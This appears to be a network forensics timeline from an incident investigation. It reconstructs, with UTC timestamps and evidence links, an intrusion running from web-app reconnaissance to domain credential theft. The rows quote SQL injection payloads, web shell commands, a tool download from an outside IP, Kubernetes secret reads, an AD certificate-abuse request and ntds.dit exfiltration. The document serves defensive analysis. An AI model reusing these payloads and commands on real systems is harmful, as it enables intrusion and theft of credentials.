# Timeline — Network Forensics

All times **UTC**. Times are the Zeek observation time on the wire (≈"occurrence" time of the
network event). Where a prior-investigation row exists it is cited as corroboration; this file
records what the *wire* shows. `[NF-xx]` links to `findings.md`.

Legend: 🟥 attacker action · 🟦 victim/server behavior · ⬜ context.

| # | UTC | Kind | Event | Host(s) | Evidence |
|---|-----|------|-------|---------|----------|
| NT-01 | 2026-12-06T18:54:14 | 🟥 | First captured attacker request `GET /` (curl/7.88.1) | web01 | NF-01 |
| NT-02 | 18:55:50 | 🟥 | `GET /robots.txt` | web01 | NF-01 |
| NT-03 | 18:56:07 | 🟥 | `GET /admin/` | web01 | NF-01 |
| NT-04 | 18:56:12 | 🟥 | First SQLi `GET /Track.aspx?ref=' UNION SELECT version()::text,…--` | web01 | NF-01 |
| NT-05 | 18:56:21 | 🟥 | SQLi `pg_read_file('/etc/passwd')` | web01 | NF-01 |
| NT-06 | 18:56:33 | 🟥 | Web-shell upload `POST /kyc/Upload.aspx` (drops `.ASHX`) | web01 | NF-02 |
| NT-07 | 19:11:28 | ⬜ | Suricata: `ET HUNTING curl User-Agent to Dotted Quad` first fire | fleet | NF-11 |
| NT-08 | 19:13:03 | 🟥 | `COPY … FROM PROGRAM` subnet port sweep (10250/8443/8080/8001/80/443/22) | lnx01 | NF-04 |
| NT-09 | 19:14:47 | 🟥 | `COPY … FROM PROGRAM` host recon (systemd units, `/opt/mizanpay`) | lnx01 | NF-03 |
| NT-10 | 19:16:17 | 🟥 | `nc` sweep 30000–30600 vs 10.10.3.10/.11 | lnx01 | NF-04 |
| NT-11 | 19:19:59 | 🟥 | `kubectl --kubeconfig /opt/mizan-deploy/kubeconfig get secrets -n kube-system` | lnx01 | NF-03 |
| NT-12 | 19:24:03 | 🟥 | LDAP enum as `MIZAN\svc_settle` via `/tmp/ld.py` (DC 636) | lnx01 | NF-05 |
| NT-13 | 19:26:23 | 🟥 | LDAP enum for DONT_EXPIRE_PASSWORD accounts + trusts | lnx01 | NF-05 |
| NT-14 | 19:38:35 | 🟥 | Capability/sudoers/docker.sock/timer recon | lnx01 | NF-03 |
| NT-15 | 19:39:29 | 🟥 | First command-shell use `GET …/s.ASHX?c=whoami && hostname …` | web01 | NF-02 |
| NT-16 | 19:44:22 | 🟥 | `sh.ASHX?c=… systeminfo; net localgroup administrators; iwr …` | web01 | NF-02 |
| NT-17 | 19:52:57 | 🟥 | `lnx01 → 37.27.52.19:8899` SYN (S0) — first C2/odd-port probe | lnx01 | NF-13 |
| NT-18 | 19:57:53 | 🟥 | `GET http://37.27.52.19/` (308) from lnx01 + k8s02 | lnx01,k8s02 | NF-06 |
| NT-19 | 20:01:56 | 🟥 | TLS to `artex.agenticir.si:443` (k8s02) | k8s02 | NF-12 |
| NT-20 | 20:16:33 | 🟥 | `f.ASHX?p=C:\Temp\artex_stage\kyc.zip` read (28,668 B) | web01 | NF-09 |
| NT-21 | 20:28:10 | 🟥 | `GET http://37.27.52.19/lib.tgz` (tool download) | lnx01 | NF-06 |
| NT-22 | 20:28:10 | ⬜ | Suricata `Dotted Quad Host TGZ Request` fires | fleet | NF-11 |
| NT-23 | 20:30:24 | 🟥 | `put.ASHX` writes `Certify.exe` to upload dir | web01 | NF-06 |
| NT-24 | 20:30:38 | 🟥 | `Certify.exe enum-templates --filter-vulnerable` | web01 | NF-07 |
| NT-25 | 20:31:30 | 🟥 | `Certify.exe enum-templates --filter-supply-subject` | web01 | NF-07 |
| NT-26 | 20:32:28 | 🟥 | `Certify.exe request --ca ca01\… --template MizanVPNUser --upn adm.r.cruz@…` | web01 | NF-07 |
| NT-27 | 20:33:57 | 🟥 | web01 → dc01 `445` (SMB) reads for `ntds.dit`/`SYSTEM` (48 MB) | web01,dc01 | NF-08 |
| NT-28 | 20:34:00 | 🟥 | **`f.ASHX?p=\\10.10.1.10\artx\SYSTEM` exfil** resp=19,472,384 | dc01→web01 | NF-08 |
| NT-29 | 20:34:04 | 🟥 | **`f.ASHX?p=\\10.10.1.10\artx\…\ntds.dit` exfil** resp=100,663,296 | dc01→web01 | NF-08 |
| NT-30 | 20:33:57 | 🟦 | web01 → AGW `10.10.4.4:80` response 120,222,595 (exfil leaving) | web01 | NF-08 |
| NT-31 | 22:48:42 | ⬜ | ws01 → web01 `80` 53.8 MB upload (rate-limited/`RSTO`) | ws01,web01 | — |
| NT-32 | 22:53:09 | 🟥 | Fleet exfil batch 1 via `f.ASHX` (ws01…ws07 hive/browser files) | web01 | NF-09 |
| NT-33 | 23:01:17 | 🟥 | `lnx01 → k8s02:10250` 111,179,371 B response (kubelet) | lnx01,k8s02 | NF-10 |
| NT-34 | 23:08:50 | 🟥 | Fleet exfil batch 2 via `f.ASHX` (ws02,ws03 hives/browser) | web01 | NF-09 |
| NT-35 | 23:41:21 | 🟥 | Last captured attacker request (`f.ASHX?p=C:\Windows\win.ini`) | web01 | NF-01 |
| NT-36 | 23:48:15–37 | ⬜ | Capture stops on 13 hosts (backup/pcap-upload burst) | fleet | NF-14 |
| NT-37 | 2026-12-07T00:41:19 | ⬜ | lnx01 capture ends | lnx01 | inventory |
| NT-38 | 2026-12-07T01:34:16 | ⬜ | k8s02 capture ends | k8s02 | inventory |

## Pre-run baseline (`20261206T0410Z`)

| # | UTC | Event |
|---|-----|-------|
| NT-B1 | 2026-12-06T04:10:27–04:12:35 | Only routine traffic; 3 Suricata stream-decode alerts (k8s01↔`57.150.59.97`:443). No attacker activity. |

## Time-model notes

- Zeek `ts` values were converted from Unix epoch to UTC (verified: `1796582902` ⇒
  2026-12-06T18:48:22Z).
- These are **occurrence** times (when traffic traversed the wire). They differ from
  **collection** time (disk/memory/triage captured after the run, per README) and from
  **ingest** times in ELK/Azure.
- The 18:46:01Z "first request to the portal" (README) precedes the capture start (18:48:12Z) and
  is therefore not on the wire; the earliest captured request is NT-01 (18:54:14Z).
